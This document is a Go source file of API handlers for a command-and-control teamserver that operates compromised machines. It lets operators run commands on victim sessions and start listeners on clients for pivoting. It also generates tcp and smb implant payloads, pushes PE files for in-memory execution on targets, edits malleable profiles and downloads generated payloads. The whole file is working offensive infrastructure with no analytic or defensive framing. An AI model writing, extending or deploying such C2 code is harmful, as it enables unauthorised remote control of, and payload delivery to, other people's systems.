package api

import (
	"encoding/base64"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"dragon/teamserver/internal/auth"
	"dragon/teamserver/internal/bridge"
	"dragon/teamserver/internal/hub"
	"dragon/teamserver/internal/models"
	"dragon/teamserver/internal/store"
	"github.com/gin-gonic/gin"
)

// Handlers holds all dependencies for the API endpoints.
type Handlers struct {
	Auth   *auth.Manager
	Bridge *bridge.Bridge
	Store  *store.Store
	Hub    *hub.Hub
}

// Login authenticates an operator and returns a JWT.
// POST /api/auth/login
func (h *Handlers) Login(c *gin.Context) {
	var req models.LoginRequest
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "username and password are required",
		})
		return
	}

	token, role, err := h.Auth.Authenticate(req.Username, req.Password)
	if err != nil {
		c.JSON(http.StatusUnauthorized, models.APIResponse{
			Success: false,
			Error:   "invalid credentials",
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.LoginResponse{
			Token:    token,
			Username: req.Username,
			Role:     role,
		},
	})
}

// GetSessions returns all active sessions from MongoDB.
// GET /api/sessions
func (h *Handlers) GetSessions(c *gin.Context) {
	// Try MongoDB first
	if h.Store.IsConnected() {
		sessions, err := h.Store.GetSessions()
		if err == nil {
			c.JSON(http.StatusOK, models.APIResponse{
				Success: true,
				Data:    sessions,
			})
			return
		}
	}

	// Fall back to asking the C2 server
	output, err := h.Bridge.Execute("clients")
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot list sessions: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data:    map[string]string{"raw": output},
	})
}

// GetSession returns a single session by ID.
// GET /api/sessions/:id
func (h *Handlers) GetSession(c *gin.Context) {
	id := c.Param("id")

	if h.Store.IsConnected() {
		session, err := h.Store.GetSession(id)
		if err == nil {
			c.JSON(http.StatusOK, models.APIResponse{
				Success: true,
				Data:    session,
			})
			return
		}
	}

	c.JSON(http.StatusNotFound, models.APIResponse{
		Success: false,
		Error:   "session not found",
	})
}

// RemoveSession removes a client from the C2 server.
// DELETE /api/sessions/:id
func (h *Handlers) RemoveSession(c *gin.Context) {
	id := c.Param("id")
	output, err := h.Bridge.Execute(fmt.Sprintf("remove_client %s", id))
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   err.Error(),
		})
		return
	}
	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data:    map[string]string{"output": output},
	})
}

// DisconnectSession signals the C server to close the connection to a client.
// POST /api/sessions/:id/disconnect
func (h *Handlers) DisconnectSession(c *gin.Context) {
	id := c.Param("id")
	output, err := h.Bridge.Execute(fmt.Sprintf("disconnect_client %s", id))
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   err.Error(),
		})
		return
	}
	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data:    map[string]string{"output": output},
	})
}

// SessionCommand sends a command to a specific session.
// It handles interact/back automatically.
// POST /api/sessions/:id/command
func (h *Handlers) SessionCommand(c *gin.Context) {
	id := c.Param("id")

	var req models.CommandRequest
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "command is required",
		})
		return
	}

	// interact + command + back on the same connection
	output, err := h.Bridge.ExecuteSession(id, req.Command)
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("command failed: %v", err),
		})
		return
	}

	// Broadcast command output as event
	h.Hub.Broadcast(models.Event{
		Type: "command_output",
		Data: map[string]string{
			"session": id,
			"command": req.Command,
			"output":  output,
		},
	})

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// RawCommand sends a raw command to the C2 server main menu.
// POST /api/command
func (h *Handlers) RawCommand(c *gin.Context) {
	var req models.CommandRequest
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "command is required",
		})
		return
	}

	// Block dangerous commands that could break the bridge
	lower := strings.ToLower(strings.TrimSpace(req.Command))
	if lower == "exit" || lower == "quit" {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "cannot use exit/quit through the API",
		})
		return
	}

	output, err := h.Bridge.Execute(req.Command)
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("command failed: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// StartListener starts a new listener on the C2 server.
// POST /api/listeners
func (h *Handlers) StartListener(c *gin.Context) {
	var req struct {
		Name     string `json:"name" binding:"required"`
		Protocol string `json:"protocol" binding:"required"`
		Port     int    `json:"port" binding:"required"`
	}

	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "name, protocol, and port are required",
		})
		return
	}

	// reload profile before starting so the latest config is applied
	h.Bridge.Execute("profile_reload")

	cmd := fmt.Sprintf("start %s %s %d", req.Name, req.Protocol, req.Port)
	output, err := h.Bridge.Execute(cmd)
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot start listener: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// StopListener stops a listener by name.
// DELETE /api/listeners/:name
func (h *Handlers) StopListener(c *gin.Context) {
	name := c.Param("name")

	cmd := fmt.Sprintf("stop %s", name)
	output, err := h.Bridge.Execute(cmd)
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot stop listener: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// ListListeners asks the C2 server for running listeners.
// GET /api/listeners
func (h *Handlers) ListListeners(c *gin.Context) {
	output, err := h.Bridge.Execute("listeners")
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot list listeners: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// GeneratePayload tells the C2 server to generate a payload for a listener.
// POST /api/generate
// Supports both level-1 and multi-level generation.
// Level 1: generate <transport> <level> <ip> <port> <listener_name>
// Level 2+ (non-SMB): generate <transport> <level> <father_ip> <father_port> <father_id> <listener_name>
// SMB: generate smb <level> <father_ip> <father_id> <listener_name>
func (h *Handlers) GeneratePayload(c *gin.Context) {
	var req struct {
		Transport    string `json:"transport" binding:"required"`
		Level        int    `json:"level" binding:"required"`
		IP           string `json:"ip" binding:"required"`
		Port         int    `json:"port"`
		ListenerName string `json:"listener_name" binding:"required"`
		FatherID     string `json:"father_id"`
	}

	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "transport, level, ip, and listener_name are required",
		})
		return
	}

	var cmd string
	transport := strings.ToLower(req.Transport)
	if transport == "" {
		transport = "tcp"
	}

	// reload profile before generating so the latest config is baked in
	h.Bridge.Execute("profile_reload")

	if transport == "smb" && req.Level >= 2 {
		// SMB multi-level: generate smb <level> <father_ip> <father_id> <listener_name>
		cmd = fmt.Sprintf("generate smb %d %s %s %s",
			req.Level, req.IP, req.FatherID, req.ListenerName)
	} else if req.Level >= 2 && req.FatherID != "" {
		// non-SMB multi-level: generate <transport> <level> <father_ip> <father_port> <father_id> <listener_name>
		cmd = fmt.Sprintf("generate %s %d %s %d %s %s",
			transport, req.Level, req.IP, req.Port, req.FatherID, req.ListenerName)
	} else {
		// level 1: generate <transport> <level> <ip> <port> <listener_name>
		cmd = fmt.Sprintf("generate %s %d %s %d %s",
			transport, req.Level, req.IP, req.Port, req.ListenerName)
	}

	output, err := h.Bridge.Execute(cmd)
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot generate payload: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// StartRemoteListener starts a listener on a connected client.
// POST /api/sessions/:id/listener
//
// C server format:
//   stlistener <parent_port> <level> <id> <name> <lport> <proto>   (non-SMB)
//   stlistener <parent_port> <level> <id> <name> smb               (SMB)
//
// parent_port = port of the listener the client is connected through
// lport = port the new listener will bind on the client
func (h *Handlers) StartRemoteListener(c *gin.Context) {
	id := c.Param("id")

	var req struct {
		Name       string `json:"name" binding:"required"`
		Protocol   string `json:"protocol" binding:"required"`
		Lport      int    `json:"lport"`
		Level      int    `json:"level"`
		ParentPort int    `json:"parent_port"`
	}

	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "name and protocol are required",
		})
		return
	}

	level := req.Level
	if level == 0 {
		level = 1
	}

	if req.ParentPort == 0 {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "parent_port is required (the port the client is connected through)",
		})
		return
	}

	// reload profile before starting so the latest config is applied
	h.Bridge.Execute("profile_reload")

	var cmd string
	proto := strings.ToLower(req.Protocol)
	if proto == "smb" {
		// stlistener <parent_port> <level> <id> <name> smb
		cmd = fmt.Sprintf("stlistener %d %d %s %s smb",
			req.ParentPort, level, id, req.Name)
	} else {
		if req.Lport == 0 {
			c.JSON(http.StatusBadRequest, models.APIResponse{
				Success: false,
				Error:   "lport is required for non-SMB listeners",
			})
			return
		}
		// stlistener <parent_port> <level> <id> <name> <lport> <proto>
		cmd = fmt.Sprintf("stlistener %d %d %s %s %d %s",
			req.ParentPort, level, id, req.Name, req.Lport, proto)
	}
	output, err := h.Bridge.Execute(cmd)
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot start remote listener: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// StopRemoteListener stops a listener on a connected client.
// DELETE /api/sessions/:id/listener/:name
func (h *Handlers) StopRemoteListener(c *gin.Context) {
	id := c.Param("id")
	name := c.Param("name")
	portStr := c.Query("port")
	levelStr := c.Query("level")

	port, _ := strconv.Atoi(portStr)
	level, _ := strconv.Atoi(levelStr)
	if level == 0 {
		level = 1
	}

	cmd := fmt.Sprintf("stop_listener %d %d %s %s", port, level, id, name)
	output, err := h.Bridge.Execute(cmd)
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot stop remote listener: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// ExecMemory receives a PE file (base64) from the GUI operator, saves it
// to a temp file, and tells the C2 server to send it to the client for
// in-memory execution. The file path is local to the teamserver host,
// matching how Cobalt Strike's execute-assembly works (file on the
// operator's machine, uploaded to the server, forwarded to the beacon).
// POST /api/sessions/:id/execmem
func (h *Handlers) ExecMemory(c *gin.Context) {
	id := c.Param("id")

	var req struct {
		Data string `json:"data" binding:"required"` // base64-encoded PE
		Args string `json:"args"`                     // optional arguments
	}

	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "data (base64 PE) is required",
		})
		return
	}

	// decode base64
	peBytes, err := base64.StdEncoding.DecodeString(req.Data)
	if err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("invalid base64: %v", err),
		})
		return
	}

	// write to temp file
	tmpDir := "./tmp_execmem"
	os.MkdirAll(tmpDir, 0700)

	tmpFile, err := os.CreateTemp(tmpDir, "pe_*.bin")
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot create temp file: %v", err),
		})
		return
	}
	tmpPath := tmpFile.Name()

	if _, err := tmpFile.Write(peBytes); err != nil {
		tmpFile.Close()
		os.Remove(tmpPath)
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot write temp file: %v", err),
		})
		return
	}
	tmpFile.Close()

	// build command: execmem_id <id> <path> [args]
	cmd := fmt.Sprintf("execmem_id %s '%s'", id, tmpPath)
	if req.Args != "" {
		cmd += " " + req.Args
	}

	// cleanup temp file after C2 has had time to read it
	defer func() {
		go func() {
			time.Sleep(10 * time.Second)
			os.Remove(tmpPath)
		}()
	}()

	output, err := h.Bridge.Execute(cmd)

	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("execmem failed: %v", err),
		})
		return
	}

	h.Hub.Broadcast(models.Event{
		Type: "exec_memory",
		Data: map[string]string{
			"session": id,
			"output":  output,
		},
	})

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// GetStatus returns the team server and C2 server status.
// GET /api/status
func (h *Handlers) GetStatus(c *gin.Context) {
	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: map[string]interface{}{
			"c2_running":      h.Bridge.IsRunning(),
			"mongo_connected": h.Store.IsConnected(),
			"ws_clients":      h.Hub.ClientCount(),
		},
	})
}

// GetProfile reads the malleable profile config file and returns its contents.
// GET /api/profile
func (h *Handlers) GetProfile(c *gin.Context) {
	data, err := os.ReadFile(h.Bridge.ProfilePath)
	if err != nil {
		c.JSON(http.StatusOK, models.APIResponse{
			Success: true,
			Data: map[string]string{
				"content": "",
				"path":    h.Bridge.ProfilePath,
			},
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: map[string]string{
			"content": string(data),
			"path":    h.Bridge.ProfilePath,
		},
	})
}

// SaveProfile writes the malleable profile config file.
// PUT /api/profile
func (h *Handlers) SaveProfile(c *gin.Context) {
	var req struct {
		Content string `json:"content" binding:"required"`
	}

	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "content is required",
		})
		return
	}

	if err := os.WriteFile(h.Bridge.ProfilePath, []byte(req.Content), 0644); err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot write profile: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: "profile saved",
		},
	})
}

// ReloadProfile tells the C2 server to reload the profile from disk.
// POST /api/profile/reload
func (h *Handlers) ReloadProfile(c *gin.Context) {
	output, err := h.Bridge.Execute("profile_reload")
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot reload profile: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// GetCurrentProfile asks the C2 server for the current profile in memory.
// GET /api/profile/current
func (h *Handlers) GetCurrentProfile(c *gin.Context) {
	output, err := h.Bridge.Execute("profile")
	if err != nil {
		c.JSON(http.StatusInternalServerError, models.APIResponse{
			Success: false,
			Error:   fmt.Sprintf("cannot get profile: %v", err),
		})
		return
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: models.CommandResponse{
			Output: output,
		},
	})
}

// ListOutputFiles lists all generated payload files in the output directory.
// GET /api/output
func (h *Handlers) ListOutputFiles(c *gin.Context) {
	outputDir := "./output"
	entries, err := os.ReadDir(outputDir)
	if err != nil {
		c.JSON(http.StatusOK, models.APIResponse{
			Success: true,
			Data:    []string{},
		})
		return
	}

	files := []string{}
	for _, e := range entries {
		if !e.IsDir() {
			files = append(files, e.Name())
		}
	}

	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data:    files,
	})
}

// DownloadOutputFile returns a generated payload as base64.
// GET /api/output/:filename
func (h *Handlers) DownloadOutputFile(c *gin.Context) {
	filename := c.Param("filename")

	clean := filepath.Base(filename)
	if clean != filename || strings.Contains(filename, "..") {
		c.JSON(http.StatusBadRequest, models.APIResponse{
			Success: false,
			Error:   "invalid filename",
		})
		return
	}

	fpath := filepath.Join("./output", clean)
	data, err := os.ReadFile(fpath)
	if err != nil {
		c.JSON(http.StatusNotFound, models.APIResponse{
			Success: false,
			Error:   "file not found",
		})
		return
	}

	encoded := base64.StdEncoding.EncodeToString(data)
	c.JSON(http.StatusOK, models.APIResponse{
		Success: true,
		Data: map[string]string{
			"filename": clean,
			"data":     encoded,
			"size":     fmt.Sprintf("%d", len(data)),
		},
	})
}